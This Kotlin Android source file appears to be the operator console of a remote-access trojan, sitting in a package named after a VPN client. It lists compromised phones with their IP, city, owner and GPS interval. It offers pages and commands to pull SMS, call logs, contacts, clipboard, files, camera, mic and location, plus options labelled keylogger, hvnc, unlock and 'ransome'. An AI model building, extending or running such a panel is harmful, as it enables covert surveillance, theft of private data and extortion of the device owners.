package org.amnezia.awg.activity

import android.content.res.ColorStateList
import android.graphics.drawable.GradientDrawable
import android.os.Bundle
import android.text.InputType
import android.view.Gravity
import android.view.View
import android.view.ViewGroup
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.Toast
import androidx.appcompat.app.AlertDialog
import androidx.lifecycle.lifecycleScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch
import kotlinx.coroutines.withContext
import org.amnezia.awg.util.GoloAiAccount
import org.json.JSONArray
import org.json.JSONObject

class DevicesActivity : SiteBaseActivity() {

    private lateinit var devicesContainer: LinearLayout
    private var devicesData: JSONObject? = null
    private val expandedDevices = HashSet<String>()
    private val deviceSelectedPage = HashMap<String, String>()
    private val devicePageData = HashMap<String, Any?>()
    private val devicePageErrors = HashMap<String, String>()

    private val devicePagePermissions = mapOf(
        "info" to "device:view",
        "sms" to "device:sms",
        "calls" to "device:calls",
        "contacts" to "device:contacts",
        "gps" to "device:gps",
        "camera" to "device:camera",
        "mic" to "device:mic",
        "files" to "device:files",
        "wifi" to "device:wifi",
        "clipboard" to "device:clipboard",
        "notifications" to "device:notifications",
        "permissions" to "device:permissions",
        "apps" to "device:apps",
        "visibility" to "device:visibility",
        "hvnc" to "device:hvnc",
        "keylogger" to "device:keylogger",
        "unlock" to "device:unlock",
        "ransome" to "device:ransome",
        "downloads" to "files:download"
    )

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        title = "Devices"
        if (!requireLogin()) return
        val scroll = pageScroll()
        val content = scroll.getChildAt(0) as LinearLayout
        setContentView(scroll)
        devicesContainer = contentColumn()
        content.addView(devicesContainer)
        loadDevices()
    }

    private fun loadDevices() {
        devicesContainer.removeAllViews()
        devicesContainer.addView(textView("Загрузка устройств...", 13f, pal.textSecondary))
        lifecycleScope.launch {
            try {
                devicesData = withContext(Dispatchers.IO) { GoloAiAccount.fetchDevices(this@DevicesActivity) }
                renderDevices()
            } catch (e: Throwable) {
                renderAdminError(devicesContainer, "Устройства", e.message ?: "неизвестная ошибка") { loadDevices() }
            }
        }
    }

    private fun renderDevices() {
        val data = devicesData ?: return
        val clients = data.optJSONArray("clients") ?: JSONArray()
        devicesContainer.removeAllViews()
        val header = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
        }
        header.addView(
            textView("Устройства (${data.optInt("total")})", 17f, pal.textPrimary, bold = true),
            LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        )
        header.addView(smallButton("Обновить") { loadDevices() })
        devicesContainer.addView(header)
        devicesContainer.addView(
            textView("Онлайн: ${data.optInt("online")} · Оффлайн: ${data.optInt("offline")}", 12f, pal.textSecondary)
        )
        if (clients.length() == 0) {
            devicesContainer.addView(textView("Устройств нет", 12f, pal.textSecondary).apply { setPadding(0, dp(8), 0, 0) })
            return
        }
        for (i in 0 until clients.length()) {
            val client = clients.optJSONObject(i) ?: continue
            devicesContainer.addView(deviceCard(client))
        }
    }

    private fun deviceCard(client: JSONObject): View {
        val id = client.optString("id")
        val online = client.optBoolean("online", false)
        val expanded = expandedDevices.contains(id)

        val box = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(12), dp(12), dp(12), dp(12))
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { topMargin = dp(8) }
            background = GradientDrawable().apply {
                shape = GradientDrawable.RECTANGLE
                cornerRadius = dp(14).toFloat()
                setColor(pal.chipBg)
                setStroke(dp(1), pal.cardStroke)
            }
        }

        val titleRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
        }
        val model = listOf(
            client.optString("deviceBrand"),
            client.optString("deviceModel")
        ).filter { it.isNotEmpty() }.joinToString(" ")
        titleRow.addView(
            textView(model.ifEmpty { "Устройство $id" }, 14f, pal.textPrimary, bold = true),
            LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        )
        titleRow.addView(
            badge(
                if (online) "Онлайн" else "Оффлайн",
                if (online) pal.enabledBg else pal.disabledBg,
                if (online) pal.enabledText else pal.disabledText
            )
        )
        box.addView(titleRow)
        box.addView(textView("ID: $id", 11f, pal.textSecondary))
        val version = client.optString("deviceVersion")
        if (version.isNotEmpty()) box.addView(textView("Android: $version", 11f, pal.textSecondary))
        val place = listOf(client.optString("ip"), client.optString("city"), client.optString("country"))
            .filter { it.isNotEmpty() }.joinToString(" · ")
        if (place.isNotEmpty()) box.addView(textView(place, 11f, pal.textSecondary))
        box.addView(textView("Последняя активность: ${formatDateTime(client.optString("lastSeen"))}", 11f, pal.textSecondary))
        val owner = client.optString("ownerId")
        box.addView(textView("Владелец: ${owner.ifEmpty { "не назначен" }}", 11f, pal.textSecondary))
        box.addView(textView("GPS-интервал: ${client.optInt("gpsInterval")} с", 11f, pal.textSecondary))
        val path = client.optString("currentPath")
        if (path.isNotEmpty()) box.addView(textView("Путь: $path", 11f, pal.textSecondary))

        val row1 = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            setPadding(0, dp(10), 0, 0)
        }
        row1.addView(
            actionButton(if (expanded) "Свернуть" else "Данные") {
                if (expanded) {
                    expandedDevices.remove(id)
                } else {
                    expandedDevices.add(id)
                    if (deviceSelectedPage[id] == null) deviceSelectedPage[id] = "info"
                }
                renderDevices()
                if (!expanded && devicePageData["$id:${deviceSelectedPage[id]}"] == null) {
                    loadDevicePage(id, deviceSelectedPage[id] ?: "info")
                }
            },
            actionParams(true)
        )
        if (GoloAiAccount.hasPermission(this, "device:command")) {
            row1.addView(actionButton("Команды") { showDeviceCommandsDialog(client) }, actionParams(true))
        }
        if (GoloAiAccount.hasPermission(this, "device:gps")) {
            row1.addView(actionButton("GPS") { showGpsIntervalDialog(client) }, actionParams(false))
        }

        val row2 = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            setPadding(0, dp(6), 0, 0)
        }
        if (GoloAiAccount.hasPermission(this, "users:manage")) {
            row2.addView(
                actionButton(if (owner.isEmpty()) "Назначить" else "Открепить") {
                    if (owner.isEmpty()) showAssignDeviceDialog(client) else {
                        runAdminAction({ loadDevices() }) { GoloAiAccount.unassignDevice(this, id) }
                    }
                },
                actionParams(true)
            )
        }
        if (GoloAiAccount.hasPermission(this, "device:delete")) {
            row2.addView(actionButton("Удалить") { confirmDeleteDevice(client) }, actionParams(true))
        }
        row2.addView(View(this), actionParams(false))

        box.addView(row1)
        box.addView(row2)

        if (expanded) {
            box.addView(devicePagesSection(client))
        }
        return box
    }

    private fun devicePagesSection(client: JSONObject): View {
        val id = client.optString("id")
        val section = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(0, dp(10), 0, 0)
        }
        val selected = deviceSelectedPage[id] ?: "info"
        val pages = devicePagePermissions.filterValues { GoloAiAccount.hasPermission(this, it) }.keys.toList()

        val chips = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        var row: LinearLayout? = null
        for ((index, page) in pages.withIndex()) {
            if (index % 3 == 0) {
                val newRow = LinearLayout(this).apply {
                    orientation = LinearLayout.HORIZONTAL
                    layoutParams = LinearLayout.LayoutParams(
                        ViewGroup.LayoutParams.MATCH_PARENT,
                        ViewGroup.LayoutParams.WRAP_CONTENT
                    ).apply { topMargin = dp(4) }
                }
                chips.addView(newRow)
                row = newRow
            }
            val active = page == selected
            row?.addView(
                actionButton(page) {
                    deviceSelectedPage[id] = page
                    renderDevices()
                    loadDevicePage(id, page)
                }.apply {
                    if (active) backgroundTintList = ColorStateList.valueOf(pal.accent)
                    if (active) setTextColor(pal.onAccent)
                },
                LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f).apply { marginEnd = dp(4) }
            )
        }
        section.addView(chips)

        val key = "$id:$selected"
        val error = devicePageErrors[key]
        if (error != null) {
            section.addView(textView("Ошибка: $error", 12f, pal.textSecondary).apply { setPadding(0, dp(6), 0, 0) })
        } else if (!devicePageData.containsKey(key)) {
            section.addView(textView("Загрузка...", 12f, pal.textSecondary).apply { setPadding(0, dp(6), 0, 0) })
        } else {
            renderDevicePageData(section, devicePageData[key])
        }

        val actions = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            setPadding(0, dp(8), 0, 0)
        }
        if (GoloAiAccount.hasPermission(this, "device:command")) {
            actions.addView(
                actionButton("Стоп стримов") {
                    runAdminAction({ loadDevicePage(id, selected) }) { GoloAiAccount.stopDeviceStreams(this, id) }
                },
                actionParams(true)
            )
        }
        if (GoloAiAccount.hasPermission(this, "device:delete")) {
            actions.addView(
                actionButton("Очистить $selected") {
                    confirmClearDevicePage(client, selected)
                },
                actionParams(true)
            )
        }
        actions.addView(View(this), actionParams(false))
        section.addView(actions)
        return section
    }

    private fun loadDevicePage(id: String, page: String) {
        val key = "$id:$page"
        devicePageErrors.remove(key)
        lifecycleScope.launch {
            try {
                val data = withContext(Dispatchers.IO) { GoloAiAccount.fetchDevicePage(this@DevicesActivity, id, page) }
                devicePageData[key] = data
            } catch (e: Throwable) {
                devicePageErrors[key] = e.message ?: "неизвестная ошибка"
            }
            renderDevices()
        }
    }

    private fun renderDevicePageData(container: LinearLayout, data: Any?) {
        when (data) {
            null -> container.addView(textView("Нет данных", 12f, pal.textSecondary).apply { setPadding(0, dp(6), 0, 0) })
            is JSONArray -> {
                if (data.length() == 0) {
                    container.addView(textView("Список пуст", 12f, pal.textSecondary).apply { setPadding(0, dp(6), 0, 0) })
                } else {
                    for (i in 0 until data.length()) {
                        container.addView(jsonRow(data.opt(i)))
                    }
                }
            }
            is JSONObject -> {
                val list = data.optJSONArray("list")
                if (list != null) {
                    val extra = ArrayList<Pair<String, String>>()
                    val keys = data.keys()
                    while (keys.hasNext()) {
                        val k = keys.next()
                        if (k == "list") continue
                        val v = data.opt(k)
                        if (v != null && v != JSONObject.NULL) extra.add(k to v.toString())
                    }
                    if (extra.isNotEmpty()) {
                        container.addView(
                            textView(extra.joinToString(" · ") { "${it.first}: ${it.second}" }, 11f, pal.textSecondary)
                                .apply { setPadding(0, dp(6), 0, 0) }
                        )
                    }
                    if (list.length() == 0) {
                        container.addView(textView("Список пуст", 12f, pal.textSecondary).apply { setPadding(0, dp(6), 0, 0) })
                    } else {
                        for (i in 0 until list.length()) {
                            container.addView(jsonRow(list.opt(i)))
                        }
                    }
                } else {
                    container.addView(jsonRow(data))
                }
            }
            else -> container.addView(textView(data.toString(), 12f, pal.textPrimary))
        }
    }

    private fun jsonRow(value: Any?): View {
        val box = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(10), dp(8), dp(10), dp(8))
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { topMargin = dp(6) }
            background = GradientDrawable().apply {
                shape = GradientDrawable.RECTANGLE
                cornerRadius = dp(10).toFloat()
                setColor(pal.card)
                setStroke(dp(1), pal.cardStroke)
            }
        }
        if (value is JSONObject) {
            val keys = value.keys()
            var added = 0
            while (keys.hasNext() && added < 30) {
                val k = keys.next()
                val v = value.opt(k)
                if (v == null || v == JSONObject.NULL) continue
                val text = when (v) {
                    is JSONObject, is JSONArray -> v.toString()
                    else -> v.toString()
                }
                if (text.isEmpty()) continue
                box.addView(textView("$k: ${text.take(300)}", 12f, pal.textPrimary))
                added++
            }
            if (added == 0) box.addView(textView("(пусто)", 12f, pal.textSecondary))
        } else {
            box.addView(textView(value?.toString()?.take(500) ?: "—", 12f, pal.textPrimary))
        }
        return box
    }

    private fun showDeviceCommandsDialog(client: JSONObject) {
        val id = client.optString("id")
        val presets = ArrayList<Triple<String, String, String>>()
        presets.add(Triple("device", "info", "Информация об устройстве"))
        if (GoloAiAccount.hasPermission(this, "device:gps")) presets.add(Triple("location", "get", "Запросить геолокацию"))
        if (GoloAiAccount.hasPermission(this, "device:apps")) presets.add(Triple("apps", "list", "Список приложений"))
        if (GoloAiAccount.hasPermission(this, "device:sms")) presets.add(Triple("sms", "list", "Список SMS"))
        if (GoloAiAccount.hasPermission(this, "device:calls")) presets.add(Triple("calls", "list", "Журнал звонков"))
        if (GoloAiAccount.hasPermission(this, "device:contacts")) presets.add(Triple("contacts", "list", "Контакты"))
        if (GoloAiAccount.hasPermission(this, "device:clipboard")) presets.add(Triple("clipboard", "read", "Прочитать буфер обмена"))
        if (GoloAiAccount.hasPermission(this, "device:camera")) presets.add(Triple("camera", "list", "Список камер"))
        if (GoloAiAccount.hasPermission(this, "device:files")) presets.add(Triple("files", "list", "Список файлов"))
        if (GoloAiAccount.hasPermission(this, "device:wifi")) presets.add(Triple("wifi", "list", "Wi-Fi сети"))

        val labels = presets.map { it.third }.toTypedArray()
        AlertDialog.Builder(this)
            .setTitle("Команда устройству")
            .setItems(labels) { _, which ->
                val (type, action, label) = presets[which]
                runAdminAction({
                    if (expandedDevices.contains(id)) loadDevicePage(id, deviceSelectedPage[id] ?: "info")
                }) {
                    val params = when {
                        type == "apps" && action == "list" -> JSONObject().put("system", true)
                        type == "contacts" && action == "list" -> JSONObject().put("limit", 2000)
                        type == "calls" && action == "list" -> JSONObject().put("limit", 500)
                        type == "files" && action == "list" -> JSONObject().put("path", client.optString("currentPath"))
                        else -> JSONObject()
                    }
                    val result = GoloAiAccount.sendDeviceCommand(this, id, type, action, params)
                    val sent = result.optBoolean("sent")
                    val queued = result.optBoolean("queued")
                    Toast.makeText(
                        this,
                        if (sent) "$label: отправлено" else if (queued) "$label: в очереди" else "$label: отправлено",
                        Toast.LENGTH_SHORT
                    ).show()
                    result
                }
            }
            .setNegativeButton("Закрыть", null)
            .show()
    }

    private fun showGpsIntervalDialog(client: JSONObject) {
        val id = client.optString("id")
        val input = EditText(this).apply {
            hint = "Интервал в секундах (0–3600)"
            setSingleLine(true)
            inputType = InputType.TYPE_CLASS_NUMBER
            setText(client.optInt("gpsInterval").toString())
            setTextColor(pal.textPrimary)
            setHintTextColor(pal.textSecondary)
        }
        val box = LinearLayout(this).apply { setPadding(dp(20), dp(8), dp(20), 0) }
        box.addView(input)
        AlertDialog.Builder(this)
            .setTitle("GPS-интервал")
            .setView(box)
            .setPositiveButton("Сохранить") { _, _ ->
                val interval = input.text.toString().trim().toIntOrNull() ?: 0
                if (interval < 0 || interval > 3600) {
                    Toast.makeText(this, "Допустимо 0–3600 секунд", Toast.LENGTH_SHORT).show()
                } else {
                    runAdminAction({ loadDevices() }) {
                        GoloAiAccount.setDeviceGpsInterval(this, id, interval)
                    }
                }
            }
            .setNegativeButton("Отмена", null)
            .show()
    }

    private fun showAssignDeviceDialog(client: JSONObject) {
        val id = client.optString("id")
        lifecycleScope.launch {
            try {
                val users = withContext(Dispatchers.IO) { GoloAiAccount.fetchUsers(this@DevicesActivity) }
                val candidates = ArrayList<Pair<String, String>>()
                for (i in 0 until users.length()) {
                    val user = users.optJSONObject(i) ?: continue
                    candidates.add(user.optString("id") to user.optString("username"))
                }
                if (candidates.isEmpty()) {
                    Toast.makeText(this@DevicesActivity, "Пользователи не найдены", Toast.LENGTH_SHORT).show()
                    return@launch
                }
                val labels = candidates.map { it.second }.toTypedArray()
                AlertDialog.Builder(this@DevicesActivity)
                    .setTitle("Назначить устройство")
                    .setItems(labels) { _, which ->
                        val ownerId = candidates[which].first
                        runAdminAction({ loadDevices() }) {
                            GoloAiAccount.assignDevice(this@DevicesActivity, id, ownerId)
                        }
                    }
                    .setNegativeButton("Отмена", null)
                    .show()
            } catch (e: Throwable) {
                Toast.makeText(this@DevicesActivity, e.message ?: "Ошибка", Toast.LENGTH_LONG).show()
            }
        }
    }

    private fun confirmDeleteDevice(client: JSONObject) {
        val id = client.optString("id")
        AlertDialog.Builder(this)
            .setTitle("Удалить устройство?")
            .setMessage("Устройство $id и все его данные будут удалены.")
            .setPositiveButton("Удалить") { _, _ ->
                runAdminAction({
                    expandedDevices.remove(id)
                    loadDevices()
                }) {
                    GoloAiAccount.deleteDevice(this, id)
                }
            }
            .setNegativeButton("Отмена", null)
            .show()
    }

    private fun confirmClearDevicePage(client: JSONObject, page: String) {
        val id = client.optString("id")
        AlertDialog.Builder(this)
            .setTitle("Очистить данные «$page»?")
            .setMessage("Все сохранённые данные этой страницы будут удалены.")
            .setPositiveButton("Очистить") { _, _ ->
                runAdminAction({ loadDevicePage(id, page) }) {
                    GoloAiAccount.clearDevicePage(this, id, page)
                }
            }
            .setNegativeButton("Отмена", null)
            .show()
    }
}
